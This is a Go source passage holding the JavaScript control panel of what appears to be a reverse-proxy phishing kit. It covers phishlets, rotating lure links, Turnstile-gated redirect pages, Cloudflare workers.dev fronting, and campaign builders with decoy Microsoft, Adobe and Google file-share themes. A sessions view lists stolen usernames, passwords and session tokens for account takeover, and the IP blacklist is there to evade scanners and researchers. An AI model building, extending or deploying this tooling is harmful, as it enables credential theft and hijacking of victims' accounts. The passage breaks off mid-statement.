package main

// cpManageJS is appended to app.js on the Control Panel. It adds the per-server
// management console (phishlets, lures, autolures, redirects, blacklist,
// settings, logs, sessions) by proxying the remote engine's API, plus the
// Session Injector bridge so take-over works from here too.
// NOTE: no backticks (Go raw string).
const cpManageJS = `
/* ============ server management ============ */
var MG = { tab: 'sessions', profile: null, plNames: [] };

function mgPid() { var m = (location.hash || '').match(/^#\/server\/([^\/?]+)/); return m ? decodeURIComponent(m[1]) : ''; }
function ep(p) { return '/api/profiles/' + mgPid() + '/engine/' + p; }
function mgPlural(n, s) { return n + ' ' + s + (n === 1 ? '' : 's'); }

// routed page
page = function () {
  var h = (location.hash || '#/servers').replace(/^#\/?/, '');
  if (h.indexOf('server/') === 0) return 'server';
  return VIEWS[h] ? h : 'servers';
};

TITLES.server = ['Server', ''];
VIEWS.server = viewServer;

async function viewServer() {
  var id = mgPid();
  if (!id) { location.hash = '#/servers'; return ''; }
  try { S.profile = await API.get('/api/profiles/' + id); } catch (e) { S.profile = null; }
  var p = S.profile || { name: id, host: '', user: '' };

  var ping = { reachable: false };
  try { ping = await API.get('/api/profiles/' + id + '/engine-ping'); } catch (e) { ping.error = e.message; }

  setHeader('Manage · ' + esc(p.name), esc(p.user) + '@' + esc(p.host) + (p.domain ? '  ·  ' + esc(p.domain) : ''),
    '<button class="btn sm" data-act="mg-reload">Refresh</button>' +
    '<button class="btn sm" data-act="nav" data-id="servers">← Servers</button>');

  var tabs = [['sessions', 'Sessions'], ['phishlets', 'Phishlets'], ['lures', 'Lures'], ['autolures', 'Autolures'],
              ['redirects', 'Redirects'], ['campaigns', 'Campaigns'], ['blacklist', 'Blacklist'], ['config', 'Settings'], ['logs', 'Logs']];
  var nav = tabs.map(function (t) {
    return '<div class="tab' + (MG.tab === t[0] ? ' active' : '') + '" data-act="mg-tab" data-id="' + t[0] + '">' + t[1] + '</div>';
  }).join('');

  var banner = '';
  if (!ping.reachable) {
    banner = '<div class="card mb14" style="border-color:var(--warn)"><b style="color:var(--warn)">Engine not reachable</b>' +
      '<div class="hint mt8">' + esc(ping.error || ('HTTP ' + (ping.status || '?'))) + '  ·  ' + esc(ping.url || '') + '</div>' +
      '<div class="hint">Set an <b>engine URL</b> in Edit if :5000 is not reachable from here.</div></div>';
  }
  var body = '';
  if (ping.reachable && MG_VIEWS[MG.tab]) {
    try { body = await MG_VIEWS[MG.tab](); } catch (e) { body = '<div class="empty">' + esc(e.message) + '</div>'; }
  }
  return banner + '<div class="tabs">' + nav + '</div><div id="mgBody">' + body + '</div>';
}

/* ---- sessions ---- */
async function mgSessions() {
  var d = await API.get(ep('sessions?limit=200'));
  if (!d.sessions.length) return '<div class="empty"><div class="big">◌</div>No sessions yet.</div>';
  var rows = d.sessions.map(function (s) {
    return '<tr class="clickable" data-act="mg-sess" data-id="' + s.id + '">' +
      '<td class="mono dim">#' + s.id + '</td>' +
      '<td><span class="badge acc">' + esc(s.phishlet) + '</span>' + ((s.custom && s.custom.verification_status === 'verified') ? ' <span class="badge ok">verified</span>' : (s.phishlet === 'dynamic' ? ((s.custom && s.custom.verification_status === 'needs_review') ? ' <span class="badge warn">review</span>' : ' <span class="badge mut">pending</span>') : '')) + '</td>' +
      '<td class="mono">' + (esc(s.username) || '<span class="dim">--</span>') + '</td>' +
      '<td class="mono">' + (esc(s.password) || '<span class="dim">--</span>') + '</td>' +
      '<td class="mono">' + esc(s.remote_addr) + '</td>' +
      '<td>' + (s.has_tokens ? '<span class="badge ok">captured</span>' : '<span class="badge mut">none</span>') + '</td>' +
      '<td class="dim">' + ago(s.create_time) + '</td></tr>';
  }).join('');
  return '<div class="card pad0"><div class="card-head"><h3>' + mgPlural(d.total, 'session') + '</h3>' +
    '<div class="actions"><button class="btn sm" data-act="mg-export">Export CSV</button>' +
    '<button class="btn sm danger" data-act="mg-sess-clear">Clear all</button></div></div>' +
    '<table><thead><tr><th>ID</th><th>Phishlet</th><th>Username</th><th>Password</th><th>IP</th><th>Tokens</th><th>Captured</th></tr></thead><tbody>' + rows + '</tbody></table></div>';
}

/* ---- phishlets ---- */
async function mgPhishlets() {
  var d = await API.get(ep('phishlets'));
  var h = '<div class="actions mb14">' +
    '<button class="btn sm primary" data-act="mg-pl-sync">Sync from local</button>' +
    '<button class="btn sm" data-act="mg-pl-add">Add phishlet</button>' +
    '<button class="btn sm" data-act="mg-pl-refresh">Reload all from disk</button>' +
    '<span class="hint" style="margin-left:8px">Sync uploads every local phishlets/*.yaml to the server and reloads the engine.</span></div>';
  h += '<div class="grid cards">';
  d.phishlets.forEach(function (p) {
    h += '<div class="card"><div class="card-head"><h3>' + esc(p.name) + ' ' +
      (p.enabled ? '<span class="badge ok">enabled</span>' : '<span class="badge mut">disabled</span>') +
      (p.bitm ? ' <span class="badge acc">BitM</span>' : '') +
      (p.hidden ? ' <span class="badge warn">hidden</span>' : '') + '</h3></div>' +
      '<div style="padding:14px 16px"><div class="kv">' +
        '<span class="k">Hostname</span><span class="v">' + esc(p.hostname || '-') + '</span>' +
        '<span class="k">Landing</span><span class="v">' + esc(p.landing_host || '-') + '</span>' +
        '<span class="k">Real login</span><span class="v">' + esc(p.login_host || '-') + '</span>' +
        '<span class="k">unauth_url</span><span class="v">' + esc(p.unauth_url || '(global)') + '</span>' +
      '</div><div class="actions mt14">' +
        (p.enabled
          ? '<button class="btn sm" data-act="mg-pl-disable" data-id="' + esc(p.name) + '">Disable</button>'
          : '<button class="btn sm primary" data-act="mg-pl-enable" data-id="' + esc(p.name) + '">Enable</button>') +
        '<button class="btn sm" data-act="mg-pl-hostname" data-id="' + esc(p.name) + '">Hostname</button>' +
        '<button class="btn sm" data-act="mg-pl-unauth" data-id="' + esc(p.name) + '">unauth_url</button>' +
        '<button class="btn sm" data-act="mg-pl-hide" data-id="' + esc(p.name) + '">' + (p.hidden ? 'Unhide' : 'Hide') + '</button>' +
        '<button class="btn sm" data-act="mg-pl-bitm" data-id="' + esc(p.name) + '">BitM profile</button>' +
        '<button class="btn sm" data-act="mg-pl-reload" data-id="' + esc(p.name) + '">Reload</button>' +
        '<button class="btn sm" data-act="mg-pl-yaml" data-id="' + esc(p.name) + '">Edit YAML</button>' +
        '<button class="btn sm" data-act="mg-pl-dns" data-id="' + esc(p.name) + '">DNS</button>' +
      '</div></div></div>';
  });
  return h + '</div>';
}

/* ---- lures ---- */
async function mgLures() {
  var d = await API.get(ep('lures'));
  var h = '<div class="actions mb14"><button class="btn sm primary" data-act="mg-lure-new">New lure</button>' +
    '<button class="btn sm" data-act="mg-auto-new">New autolure</button></div>';
  if (!d.lures.length) return h + '<div class="empty"><div class="big">⚲</div>No lures.</div>';
  h += '<div class="card pad0"><table><thead><tr><th>ID</th><th>Phishlet</th><th>Link</th><th>Info</th><th>State</th><th></th></tr></thead><tbody>';
  d.lures.forEach(function (l) {
    h += '<tr><td class="mono dim">#' + l.id + '</td><td><span class="badge acc">' + esc(l.phishlet) + '</span></td>' +
      '<td class="mono"><span class="copy" data-act="copy" data-copy="' + esc(l.link) + '">' + esc(l.link) + ' ⧉</span></td>' +
      '<td class="dim">' + esc(l.info || '-') + '</td>' +
      '<td>' + (l.paused ? '<span class="badge warn">paused</span>' : (l.active ? '<span class="badge ok">active</span>' : '<span class="badge mut">scheduled</span>')) +
      (l.auto_rotate ? ' <span class="badge mut">auto</span>' : '') + '</td>' +
      '<td class="right actions">' +
        '<button class="btn xs sm" data-act="mg-lure-edit" data-id="' + l.id + '">Edit</button>' +
        '<button class="btn xs sm" data-act="mg-lure-clone" data-id="' + l.id + '">Clone</button>' +
        (l.paused ? '<button class="btn xs sm ok" data-act="mg-lure-unpause" data-id="' + l.id + '">Resume</button>'
                  : '<button class="btn xs sm" data-act="mg-lure-pause" data-id="' + l.id + '">Pause</button>') +
        '<button class="btn xs sm danger" data-act="mg-lure-del" data-id="' + l.id + '">Del</button>' +
      '</td></tr>';
  });
  return h + '</tbody></table></div>';
}

/* ---- autolures ---- */
async function mgAutolures() {
  var d = await API.get(ep('autolures'));
  var h = '<div class="actions mb14"><button class="btn sm primary" data-act="mg-auto-new">New autolure</button></div>';
  if (!d.autolures.length) return h + '<div class="empty"><div class="big">↻</div>No autolures. Share the gateway URL only - the path rotates.</div>';
  h += '<div class="card pad0"><table><thead><tr><th>ID</th><th>Phishlet</th><th>Gateway (share)</th><th>Active path</th><th>Next</th><th>Notify</th><th></th></tr></thead><tbody>';
  d.autolures.forEach(function (l) {
    var secs = l.next_rotate - d.now;
    h += '<tr><td class="mono dim">#' + l.id + '</td><td><span class="badge acc">' + esc(l.phishlet) + '</span></td>' +
      '<td class="mono copy" data-act="copy" data-copy="' + esc(l.gateway) + '">' + esc(l.gateway) + ' ⧉</td>' +
      '<td class="mono trunc">' + esc(l.link) + '</td>' +
      '<td class="mono">' + (secs > 0 ? Math.floor(secs / 60) + 'm ' + (secs % 60) + 's' : 'rotating…') + '</td>' +
      '<td>' + (l.rotate_notify ? '<span class="badge ok">on</span>' : '<span class="badge mut">off</span>') + '</td>' +
      '<td class="right actions"><button class="btn xs sm" data-act="mg-auto-notify" data-id="' + l.id + '" data-on="' + (l.rotate_notify ? '0' : '1') + '">Notify</button>' +
      '<button class="btn xs sm danger" data-act="mg-lure-del" data-id="' + l.id + '">Del</button></td></tr>';
  });
  return h + '</tbody></table></div>';
}

/* ---- redirects + templates ---- */
async function mgRedirects() {
  var list = await API.get(ep('redirects'));
  var tpls = { templates: [] };
  try { tpls = await API.get(ep('redirect-templates')); } catch (e) {}
  var rows = list.redirects.map(function (r) {
    return '<tr><td class="mono dim">#' + r.id + '</td><td class="mono">' + esc(r.host) +
      (r.front_on && r.front_url ? '<div class="mono dim trunc" title="' + esc(r.front_url) + '">' + esc(r.front_url) + '</div>' : '') + '</td>' +
      '<td class="mono">' + esc(r.file) + '</td><td class="mono trunc">' + esc(r.target_url || '-') + '</td>' +
      '<td>' + (r.turnstile ? '<span class="badge warn">' + esc(r.turnstile_type || 'on') + '</span>' : '<span class="badge mut">off</span>') + '</td>' +
      '<td class="right actions"><button class="btn xs sm" data-act="mg-redir-edit" data-id="' + r.id + '">Edit</button>' +
      '<button class="btn xs sm" data-act="mg-redir-preview" data-id="' + esc(r.host) + '">Open</button>' +
      '<button class="btn xs sm danger" data-act="mg-redir-del" data-id="' + r.id + '">Del</button></td></tr>';
  }).join('') || '<tr><td colspan="6" class="dim center">none configured</td></tr>';

  var cards = tpls.templates.map(function (t) {
    return '<div class="tplcard" data-act="mg-redir-new" data-id="' + esc(t.slug) + '">' +
      '<div class="tplthumb"><iframe loading="lazy" src="' + ep('redirect-templates/' + esc(t.slug) + '?target=https://login.microsoftonline.com/') + '"></iframe></div>' +
      '<div class="tplmeta"><b>' + esc(t.title) + '</b><span class="dim">' + esc(t.category) + (t.has_slot ? ' · slot' : '') + '</span>' +
      '<div class="hint">' + esc(t.description) + '</div></div></div>';
  }).join('');

  return '<div class="actions mb14"><button class="btn sm" data-act="mg-preflight">Pre-flight (what a crawler sees)</button></div>' +
    '<div class="card pad0 mb14"><div class="card-head"><h3>Active redirect pages</h3><span class="dim mono" style="font-size:11px">' + esc(list.dir) + '</span></div>' +
    '<table><thead><tr><th>ID</th><th>Host</th><th>File</th><th>Target</th><th>Turnstile</th><th></th></tr></thead><tbody>' + rows + '</tbody></table></div>' +
    '<h3 style="font-size:13px;margin:6px 0 10px">Template library</h3>' +
    '<div class="tplgrid">' + (cards || '<span class="dim">no templates</span>') + '</div>';
}

/* ---- universal campaigns ---- */
async function mgCampaigns() {
  var d = await API.get(ep('campaigns'));
  MG.camps = d.campaigns || [];
  var base = d.base_url || '';
  var rows = MG.camps.map(function (c) {
    var provs = (c.provider_order || Object.keys(c.providers || {})).map(function (k) {
      var p = (c.providers || {})[k] || {};
      return k + (p.hidden ? ' (hidden)' : '');
    }).join(', ') || '-';
    return '<tr><td class="mono">' + esc(c.slug) + '</td><td>' + esc(c.name || '') + '</td>' +
      '<td>' + (c.enabled ? '<span class="badge ok">enabled</span>' : '<span class="badge mut">disabled</span>') + '</td>' +
      '<td class="mono">' + esc(c.effective_host || '') + '</td><td class="mono">' + esc(provs) + '</td>' +
      '<td class="right actions"><button class="btn xs sm primary" data-act="mg-camp-link" data-id="' + esc(c.slug) + '">Links</button>' +
      '<button class="btn xs sm" data-act="mg-camp-edit" data-id="' + esc(c.slug) + '">Edit</button>' +
      '<button class="btn xs sm danger" data-act="mg-camp-del" data-id="' + esc(c.slug) + '">Del</button></td></tr>';
  }).join('') || '<tr><td colspan="6" class="dim center">none configured</td></tr>';
  var first = MG.camps[0];
  var sample = first ? (first.sender_url || '') : (base + '<slug>?login_hint={email}');
  return '<div class="card mb14"><div class="card-head"><h3>Universal campaign links</h3>' +
    '<div class="actions"><button class="btn sm primary" data-act="mg-camp-new">New campaign</button>' +
    '<button class="btn sm" data-act="mg-camp-deploy-front">Deploy workers.dev</button></div></div>' +
    '<div style="padding:14px 16px"><div class="hint">Sender link: <span class="mono">' + esc(sample) + '</span>. Your sender fills {email}; no per-recipient tokens needed. Edit a campaign to change its fallback subdomain, providers, file-share design, background image or custom CSS.</div></div></div>' +
    '<div class="card pad0"><table><thead><tr><th>Slug</th><th>Name</th><th>State</th><th>Fallback host</th><th>Providers</th><th></th></tr></thead><tbody>' + rows + '</tbody></table></div>';
}

function mgProvRow(k, l, u, icon, hidden) {
  return '<div class="row mg-cprov" data-cprov style="gap:6px;align-items:center;margin-bottom:6px">' +
    '<input data-cpk placeholder="key" value="' + esc(k || '') + '" style="max-width:110px">' +
    '<input data-cpl placeholder="Label" value="' + esc(l || '') + '">' +
    '<input data-cpu placeholder="https://destination" value="' + esc(u || '') + '">' +
    '<input data-cpi placeholder="icon URL / key" value="' + esc(icon || '') + '" style="max-width:120px" title="Icon: image URL, preset key or short text">' +
    '<label class="switch" title="Hide from fallback buttons"><input type="checkbox" data-cph' + (hidden ? ' checked' : '') + '><span class="track"></span></label>' +
    '<button type="button" class="btn xs sm danger" data-act="mg-camp-prov-del">x</button></div>';
}

var MG_CAMP_THEME_PRESETS = {
  excel: { brand: 'Microsoft Excel', topNote: 'Secure file share', fileType: 'XLS', fileName: 'Q4_Budget_Review.xlsx', fileMeta: 'Excel Workbook · 2.4 MB', sharedBy: 'Sarah Mitchell', title: 'Sign in to view this document', pageTitle: 'Q4_Budget_Review.xlsx', subtitle: 'This file was shared with you securely. Enter your email address to continue.', button: 'Continue to view file', footer: 'Protected file sharing', accent: '#107c41', blur: 5, dim: 20 },
  pdf: { brand: 'Adobe Document Cloud', topNote: 'Secure document', fileType: 'PDF', fileName: 'Invoice_2026_0418.pdf', fileMeta: '2 pages · 1.8 MB', sharedBy: 'Daniel Mercer', title: 'You have a document to review', pageTitle: 'Invoice_2026_0418.pdf', subtitle: 'Sign in to view the document securely. It will open right after verification.', button: 'View document', footer: 'Adobe Document Cloud · Secure document sharing', accent: '#c81e23', blur: 4, dim: 26 },
  drive: { brand: 'Google Drive', topNote: 'Shared with you', fileType: 'XLS', fileName: 'Project_Budget_2026.xlsx', fileMeta: '1.1 MB', sharedBy: 'Alex Morgan', title: 'Sign in to continue', pageTitle: 'Project_Budget_2026.xlsx', subtitle: 'A file has been shared with you. Sign in with your email to view and download it.', button: 'Open shared file', footer: 'Google Drive · Secure file sharing', accent: '#1a73e8', blur: 4, dim: 14 },
  enterprise: { brand: 'Microsoft OneDrive', topNote: 'Shared with you', fileType: 'XLS', fileName: 'FY26_Revenue_Model_v4.xlsx', fileMeta: 'Excel Workbook · 4.8 MB', sharedBy: 'Finance Team', title: "You've been invited to view", pageTitle: 'FY26_Revenue_Model_v4.xlsx', subtitle: 'Enter your email address to access this shared file securely.', button: 'Continue', footer: 'Secure enterprise file sharing', accent: '#2b7de9', blur: 5, dim: 44 }
};
function mgCampaignApplyThemePreset(theme) {
  var p = MG_CAMP_THEME_PRESETS[theme];
  if (!p) return;
  function set(id, val) { var e = document.getElementById(id); if (e) e.value = val; }
  set('cBrand', p.brand); set('cTopNote', p.topNote); set('cFileType', p.fileType); set('cFileName', p.fileName);
  set('cFileMeta', p.fileMeta); set('cSharedBy', p.sharedBy); set('cTitle', p.title); set('cPageTitle', p.pageTitle);
  set('cSubtitle', p.subtitle); set('cButton', p.button); set('cFooter', p.footer); set('cAccent', p.accent);
  set('cBlur', String(p.blur)); set('cDim', String(p.dim));
}

function mgCampLinkRow(l) {
  l = l || {};
  var frontOpts = [['', 'inherit'], ['on', 'on'], ['off', 'off']].map(function (x) {
    return '<option value="' + x[0] + '"' + ((l.front || '') === x[0] ? ' selected' : '') + '>' + x[1] + '</option>';
  }).join('');
  return '<div class="row" data-clink style="gap:6px;align-items:center;margin-bottom:6px">' +
    '<input data-clslug placeholder="slug" value="' + esc(l.slug || '') + '" style="max-width:130px">' +
    '<input data-cllabel placeholder="Label" value="' + esc(l.label || '') + '" style="max-width:150px">' +
    '<input data-clhost placeholder="optional subdomain" value="' + esc(l.host || '') + '" style="max-width:190px">' +
    '<select data-clfront style="max-width:110px" title="workers.dev front">' + frontOpts + '</select>' +
    '<input data-clworker placeholder="workers.dev label" value="' + esc(l.front_worker || '') + '" style="max-width:170px" title="workers.dev label; empty uses the link slug">' +
    '<label class="switch" title="Enabled"><input type="checkbox" data-clenabled' + (l.enabled === false ? '' : ' checked') + '><span class="track"></span></label>' +
    '<button type="button" class="btn xs sm danger" data-act="mg-camp-link-del">x</button></div>';
}

function mgCampaignModal(c) {
  c = c || {};
  var provs = c.providers || {};
  var order = c.provider_order || Object.keys(provs);
  order.forEach(function (k) { if (!provs[k]) order = order.filter(function (x) { return x !== k; }); });
  Object.keys(provs).forEach(function (k) { if (order.indexOf(k) < 0) order.push(k); });
  var provHTML = order.map(function (k) {
    var p = provs[k] || {};
    return mgProvRow(k, p.label || '', p.url || '', p.icon || '', !!p.hidden);
  }).join('');
  var extraLinks = (c.links || []).filter(function (l) { return l && !l.is_primary; });
  var linkHTML = extraLinks.map(function (l) { return mgCampLinkRow(l); }).join('');
  var frontOpts = [['', 'inherit global'], ['on', 'on - publish a workers.dev link'], ['off', 'off - plain links only']].map(function (x) {
    return '<option value="' + x[0] + '"' + ((c.front || '') === x[0] ? ' selected' : '') + '>' + x[1] + '</option>';
  }).join('');
  var dm = Object.keys(c.domain_map || {}).map(function (k) { return k + '=' + c.domain_map[k]; }).join('\n');
  var themeOpts = [['excel', 'Excel spreadsheet share'], ['pdf', 'PDF document share'], ['drive', 'Google Drive share'], ['enterprise', 'Dark enterprise workspace']].map(function (x) {
    return '<option value="' + x[0] + '"' + ((c.fallback_theme || 'excel') === x[0] ? ' selected' : '') + '>' + x[1] + '</option>';
  }).join('');
  var bgPreview = c.fallback_bg_url ? '<img src="' + esc(c.fallback_bg_url) + '" alt="background" style="max-width:180px;max-height:90px;border-radius:6px;border:1px solid var(--border);display:block;margin-bottom:8px">' : '<span class="hint">No custom background uploaded. The selected theme scene is used.</span>';
  var bgRemove = c.fallback_bg_file ? '<label class="switch mb14"><input type="checkbox" id="cBgRemove"><span class="track"></span><span class="muted">Remove uploaded background</span></label>' : '';
  function fld(label, id, val, ph, hint) { return '<div class="field"><label>' + label + '</label><input id="' + id + '" value="' + esc(val === undefined || val === null ? '' : val) + '"' + (ph ? ' placeholder="' + esc(ph) + '"' : '') + '>' + (hint ? '<span class="hint">' + esc(hint) + '</span>' : '') + '</div>'; }
  function sec(title) { return '<div class="muted" style="margin:18px 0 10px;font-weight:700;font-size:12px;letter-spacing:.06em;text-transform:uppercase">' + title + '</div>'; }
  openModal(c.slug ? 'Edit campaign - ' + esc(c.slug) : 'New campaign',
    '<div id="mgCampErr" style="color:var(--err);margin-bottom:8px"></div>' +
    sec('Basics') +
    '<div class="row">' + fld('Slug (URL path)', 'cSlug', c.slug || '', 'universal') + fld('Name', 'cName', c.name || '', 'Universal campaign') + '</div>' +
    '<div class="row">' + fld('Fallback subdomain', 'cHost', c.host || '', c.effective_host || 'go', 'Use "files" or "files.workaccountshq.com". Empty keeps go.<baseDomain>.') + fld('Token expiry (days)', 'cDays', c.expire_days || 30, '30') + '</div>' +
    '<label class="switch mb14"><input type="checkbox" id="cEnabled"' + (c.enabled === false ? '' : ' checked') + '><span class="track"></span><span class="muted">Enabled</span></label>' +
    fld('Fallback template', 'cFallback', c.fallback_template || 'provider-router', 'provider-router', 'Keep provider-router.') +
    sec('Additional campaign links') +
    '<div id="cLinkRows">' + linkHTML + '</div>' +
    '<button type="button" class="btn xs sm" data-act="mg-camp-link-add">+ Add campaign link</button>' +
    '<div class="hint mt8" style="margin-bottom:14px">Each extra link is a separate public path (/c/&lt;slug&gt;) for this same campaign, with optional own subdomain and workers.dev front. The primary link is the campaign slug itself.</div>' +
    sec('Cloudflare workers.dev front') +
    '<div class="row"><div class="field" style="max-width:220px"><label>Primary link front</label><select id="cFront">' + frontOpts + '</select></div>' +
    '<div class="field" style="max-width:230px"><label>Primary workers.dev label</label><input id="cFrontWorker" value="' + esc(c.front_worker || '') + '" placeholder="' + esc(c.slug || 'campaign') + '"><span class="hint">empty uses the campaign slug</span></div>' +
    (c.front_url ? '<div class="field" style="flex:2"><label>Primary front link</label><input value="' + esc(c.front_url) + '" readonly><span class="hint">' + (c.front_on ? 'published' : 'currently off') + '</span></div>' : '') + '</div>' +
    sec('Providers (buttons on the fallback page)') +
    '<div id="cProvRows">' + provHTML + '</div>' +
    '<button type="button" class="btn xs sm" data-act="mg-camp-prov-add">+ Add provider</button>' +
    '<div class="hint mt8">Uncheck the switch to hide a provider from the fallback buttons while keeping its URL for automatic routing. Microsoft 365 can stay hidden for that reason.</div>' +
    '<div class="field mt14"><label>Domain overrides (domain=provider per line)</label><textarea id="cDomains" rows="3" placeholder="company.com=google">' + esc(dm) + '</textarea></div>' +
    '<label class="switch mb14"><input type="checkbox" id="cMx"' + (c.mx_lookup ? ' checked' : '') + '><span class="track"></span><span class="muted">Try MX lookup for custom domains</span></label>' +
    sec('File-share design') +
    '<div class="field"><label>Preset theme</label><select id="cTheme">' + themeOpts + '</select></div>' +
    '<div class="row">' + fld('Brand / app name', 'cBrand', c.fallback_brand || '') + fld('Top right note', 'cTopNote', c.fallback_top_note || '') + '</div>' +
    '<div class="row">' + fld('File badge (XLS, PDF...)', 'cFileType', c.fallback_file_type || '') + fld('File name', 'cFileName', c.fallback_file_name || '') + '</div>' +
    '<div class="row">' + fld('File details', 'cFileMeta', c.fallback_file_meta || '') + fld('Shared by', 'cSharedBy', c.fallback_shared_by || '') + '</div>' +
    '<div class="row">' + fld('Heading', 'cTitle', c.fallback_title || '') + fld('Browser tab title', 'cPageTitle', c.fallback_page_title || '') + '</div>' +
    fld('Subtitle', 'cSubtitle', c.fallback_subtitle || '') +
    '<div class="row">' + fld('Email label', 'cEmailLabel', c.fallback_email_label || '') + fld('Email placeholder', 'cEmailPlaceholder', c.fallback_email_placeholder || '') + '</div>' +
    '<div class="row">' + fld('Button text', 'cButton', c.fallback_button || '') + fld('Provider section label', 'cProviderLabel', c.fallback_provider_label || '') + '</div>' +
    fld('Form note (unknown provider)', 'cFormNote', c.fallback_form_note || '') +
    '<div class="row">' + fld('Footer', 'cFooter', c.fallback_footer || '') + fld('Accent color', 'cAccent', c.fallback_accent || '#107c41', '#107c41') + '</div>' +
    '<div class="row">' + fld('Logo URL or preset (optional)', 'cLogo', c.fallback_logo || '', '') + fld('Background blur (1-40 px)', 'cBlur', c.fallback_bg_blur || 10, '10') + fld('Background dim (1-95 %)', 'cDim', c.fallback_bg_dim || 35, '35') + '</div>' +
    '<div class="field"><label>Upload background image (PNG, JPEG, WebP, GIF, max 4 MB)</label>' + bgPreview + '<input type="file" id="cBgFile" accept="image/png,image/jpeg,image/webp,image/gif">' + bgRemove + '<span class="hint">Overrides the theme scene. Blur and dim still apply.</span></div>' +
    '<div class="field"><label>Document download after capture</label>' +
      (c.has_download ? '<div class="hint" style="margin-bottom:6px">Current: <b>' + esc(c.download_name || 'document') + '</b>. This file is only offered after credentials and cookies are captured.</div>' : '<span class="hint">Optional. Victims only see the download after credentials and cookies are captured; it is never exposed before that.</span>') +
      '<input type="file" id="cDocFile">' +
      (c.has_download ? '<label class="switch" style="margin-top:8px"><input type="checkbox" id="cDocRemove"><span class="track"></span><span class="muted">Remove document</span></label>' : '') +
    '</div>' +
    '<div class="field"><label>Custom CSS (advanced)</label><textarea id="cCSS" rows="5" spellcheck="false" style="font-family:var(--mono);font-size:12px" placeholder=".card { border-radius: 4px; }">' + esc(c.fallback_css || '') + '</textarea></div>' +
    sec('Unknown provider capture') +
    '<label class="switch mb14"><input type="checkbox" id="cDynamic"' + (c.dynamic_capture ? ' checked' : '') + '><span class="track"></span><span class="muted">Enable dynamic provider capture (second page: common providers + custom email service link)</span></label>' +
    '<div class="row">' + fld('Second page heading', 'cDynTitle', c.dynamic_title || '') + fld('Second page button', 'cDynButton', c.dynamic_button || '') + '</div>' +
    fld('Second page subtitle', 'cDynSubtitle', c.dynamic_subtitle || '') +
    '<div class="row">' + fld('Custom link label', 'cDynLinkLabel', c.dynamic_link_label || '') + fld('Custom link placeholder', 'cDynLinkPlaceholder', c.dynamic_link_placeholder || '') + '</div>' +
    '<div class="field"><label>Common providers on second page (Label | URL per line)</label><textarea id="cDynCommon" rows="7" placeholder="Yahoo Mail | https://login.yahoo.com/">' + esc((c.dynamic_common || []).map(function (x) { return (x.label || '') + ' | ' + (x.url || ''); }).join('\n')) + '</textarea><span class="hint">Leave all lines removed to use the built-in list. Remove or edit lines to customise the buttons.</span></div>' +
    '<div class="actions"><button class="btn primary" data-act="mg-camp-save" data-id="' + esc(c.slug || '') + '">Save campaign</button>' +
    '<button type="button" class="btn" data-act="mg-camp-deploy-front">Deploy workers.dev</button></div>', true);
  if (!c.slug) { mgCampaignApplyThemePreset(c.fallback_theme || 'excel'); }
}

/* ---- blacklist ---- */
async function mgBlacklist() {
  var d = await API.get(ep('blacklist?limit=1000'));
  var modes = [['off', 'Off'], ['unauth', 'Block unauth only (recommended)'], ['noadd', 'Redirect, do not store'], ['all', 'Block everyone']];
  var mopts = modes.map(function (m) { return '<option value="' + m[0] + '"' + (d.mode === m[0] ? ' selected' : '') + '>' + m[1] + '</option>'; }).join('');
  var ips = d.ips.map(function (ip) {
    return '<tr><td class="mono">' + esc(ip) + '</td><td class="right"><button class="btn xs sm danger" data-act="mg-bl-del" data-id="' + esc(ip) + '">Remove</button></td></tr>';
  }).join('') || '<tr><td colspan="2" class="dim center">empty</td></tr>';
  return '<div class="grid stats mb14">' +
      '<div class="card"><div class="stat-label">Blocked IPs</div><div class="stat-value">' + d.count + '</div></div>' +
      '<div class="card"><div class="stat-label">Masks</div><div class="stat-value">' + d.masks + '</div></div>' +
      '<div class="card"><div class="stat-label">Mode</div><select id="mgBlMode" class="mt8">' + mopts + '</select></div>' +
    '</div>' +
    '<div class="card mb14"><div class="card-head"><h3>Add IP</h3></div><div style="padding:14px 16px"><form data-form="mgbl" class="row">' +
      '<div class="field" style="flex:1"><input name="ip" placeholder="1.2.3.4" required></div><button class="btn primary" type="submit">Add</button></form></div></div>' +
    '<div class="card pad0"><table><tbody>' + ips + '</tbody></table></div>';
}

/* ---- engine settings ---- */
async function mgConfig() {
  var c = await API.get(ep('config'));
  var g = c.general, t = c.telegram, gp = c.gophish;
  var pls = { phishlets: [] };
  try { pls = await API.get(ep('phishlets')); } catch (e) {}
  MG.plNames = (pls.phishlets || []).map(function (x) { return x.name; });
  function f(l, k, v, h, type) {
    return '<div class="field"><label>' + esc(l) + '</label><input data-mcfg="' + k + '" type="' + (type || 'text') + '" value="' + esc(v === null || v === undefined ? '' : v) + '">' + (h ? '<span class="hint">' + esc(h) + '</span>' : '') + '</div>';
  }
  function sw(l, k, on, h) { return '<label class="switch mb14"><input type="checkbox" data-mcfgsw="' + k + '"' + (on ? ' checked' : '') + '><span class="track"></span><span class="muted">' + esc(l) + '</span></label>' + (h ? '<div class="hint" style="margin-top:-8px;margin-bottom:12px">' + esc(h) + '</div>' : ''); }
  function sel(l, k, v, opts, h) {
    var o = opts.map(function (x) { return '<option value="' + esc(x[0]) + '"' + ((v || '') === x[0] ? ' selected' : '') + '>' + esc(x[1]) + '</option>'; }).join('');
    return '<div class="field"><label>' + esc(l) + '</label><select data-mcfg="' + k + '">' + o + '</select>' + (h ? '<span class="hint">' + esc(h) + '</span>' : '') + '</div>';
  }
  return '<div class="card"><div class="card-body">' +
    '<div class="row"><div class="field"><label>Domain</label><input data-mcfg="domain" value="' + esc(g.domain) + '"></div>' +
    '<div class="field"><label>External IP</label><input data-mcfg="external_ipv4" value="' + esc(g.external_ipv4) + '"></div></div>' +
    '<div class="row"><div class="field"><label>unauth_url</label><input data-mcfg="unauth_url" value="' + esc(g.unauth_url) + '"></div>' +
    '<div class="field"><label>Dashboard subdomain</label><input data-mcfg="dashboardsub" value="' + esc(g.dashboard_sub) + '"></div></div>' +
    '<div class="row"><div class="field"><label>Dashboard admin user</label><input data-mcfg="dashboard_user" value="' + esc(g.dashboard_user || '') + '"></div>' +
    '<div class="field"><label>Dashboard admin password</label><input data-mcfg="dashboard_pass" type="password" placeholder="' + esc(g.dashboard_pass_set ? 'saved - leave blank to keep' : 'not set') + '"></div></div>' +
    sw('unauth_redirect (302 decoy)', 'unauth_redirect', g.unauth_redirect) +
    sw('strip_headers', 'strip_headers', g.strip_headers) +
    sel('login_prompt (what the provider is asked to show)', 'login_prompt', g.login_prompt,
      [['login', 'login - always ask for credentials'], ['select_account', 'select_account - show the account picker'], ['off', 'off - never prompt (session-only)']],
      'login adds prompt=login, select_account shows the account tile so a returning visitor picks their account and skips typing the email, off never prompts and only captures a session. force_login on|off still works as an alias. SAML/WS-Fed hops use wfresh=0 unless off.') +
